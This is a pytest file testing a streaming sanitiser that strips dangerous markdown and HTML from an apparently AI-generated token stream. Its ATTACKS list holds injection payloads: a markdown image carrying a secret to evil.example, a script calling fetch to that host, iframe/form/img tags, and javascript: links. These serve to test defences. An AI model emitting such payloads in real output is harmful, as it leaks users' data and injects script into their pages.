"""Streaming sanitiser: the result must not depend on how the model's tokens are split."""

import random

import pytest

from app.core.sanitize import sanitize_markdown, sanitize_stream

ATTACKS = [
    "See ![x](http://evil.example/?q=secret) now",
    "Tag <img src=http://evil.example/a.png> inline",
    "Upper <IMG SRC=\"http://evil.example/a.png\" onerror=x> case",
    "Ref ![alt][1] image",
    "Run <script>fetch('http://evil.example')</script> here",
    "Frame <iframe src=http://evil.example></iframe> there",
    "<form action=http://evil.example><input name=pw></form>",
    "Click [here](javascript:alert(1)) please",
    "Click [here](  JavaScript:alert(1)) please",
    "Auto <javascript:alert(1)> link and <data:text/html,x> link",
    "Comment <!-- hidden --> and <?php x ?>",
    "Mixed ![a](http://e/1) text <img src=x> [b](vbscript:x) <svg onload=x>",
    "Plain text with no risk at all.",
]
SAFE_TEXT = [
    "Generic List<String> and Map<K, V> stay readable, as do a < b and x<3.",
    "A normal [link](https://example.com/page) and footnote[1] and arr[1](x).",
    "Exclamation! Brackets] and (parens) and ![ unfinished",
]
FORBIDDEN = ("<img", "<script", "<iframe", "<form", "<svg", "javascript:", "vbscript:", "data:text", "<!--", "<?php")


def _splits(text: str, seed: int) -> list[str]:
    rng = random.Random(seed)
    pieces, i = [], 0
    while i < len(text):
        step = rng.choice([1, 1, 2, 3, 5, 8])
        pieces.append(text[i:i + step])
        i += step
    return pieces


@pytest.mark.parametrize("text", ATTACKS)
def test_attacks_are_neutralised_identically_whatever_the_token_boundaries(text):
    expected = sanitize_markdown(text)
    assert not any(bad in expected.lower() for bad in FORBIDDEN), expected
    if "![" in text or "<img" in text.lower():  # images must not leave their URL behind (tags keep their text)
        assert "evil.example" not in expected
    for seed in range(60):
        emitted = list(sanitize_stream(_splits(text, seed)))
        joined = "".join(emitted)
        assert joined == expected, (seed, emitted)
        assert not any(bad in piece.lower() for piece in emitted for bad in FORBIDDEN)  # not even transiently
        if "![" in text or "<img" in text.lower():
            assert "evil.example" not in joined


@pytest.mark.parametrize("text", SAFE_TEXT)
def test_ordinary_text_is_preserved_when_streamed(text):
    for seed in range(40):
        assert "".join(sanitize_stream(_splits(text, seed))) == sanitize_markdown(text)
    assert "List<String>" in sanitize_markdown(SAFE_TEXT[0]) and "[link](https://example.com/page)" in sanitize_markdown(SAFE_TEXT[1])


def test_the_regression_a_split_img_tag_no_longer_leaks_its_attributes():
    for tokens in (["x <img ", "src=http://evil.example/a.png>", " y"], ["x <", "img src=http://evil.example/a.png>", " y"]):
        emitted = list(sanitize_stream(tokens))
        assert "evil.example" not in "".join(emitted) and "".join(emitted) == "x  y"


def test_a_huge_unterminated_image_is_broken_not_emitted_as_an_image():
    text = "start ![" + "a" * 6000 + "](http://evil.example/x) end"
    emitted = list(sanitize_stream([text[i:i + 50] for i in range(0, len(text), 50)]))
    joined = "".join(emitted)
    assert "![" not in joined and "![" not in "".join(emitted[:-1]) and joined.startswith("start [")
    assert "".join(sanitize_stream([text])) == sanitize_markdown("".join(sanitize_stream([text])))  # idempotent


def test_sanitising_is_idempotent_and_leaves_legit_markdown_alone():
    for text in ATTACKS + SAFE_TEXT:
        once = sanitize_markdown(text)
        assert sanitize_markdown(once) == once
    assert sanitize_markdown("**bold** `code` > quote\n\n- item") == "**bold** `code` > quote\n\n- item"


def test_reference_style_dangerous_definitions_are_removed_from_final_text():
    assert "javascript" not in sanitize_markdown("Text [a][x]\n\n[x]: javascript:alert(1)\n")
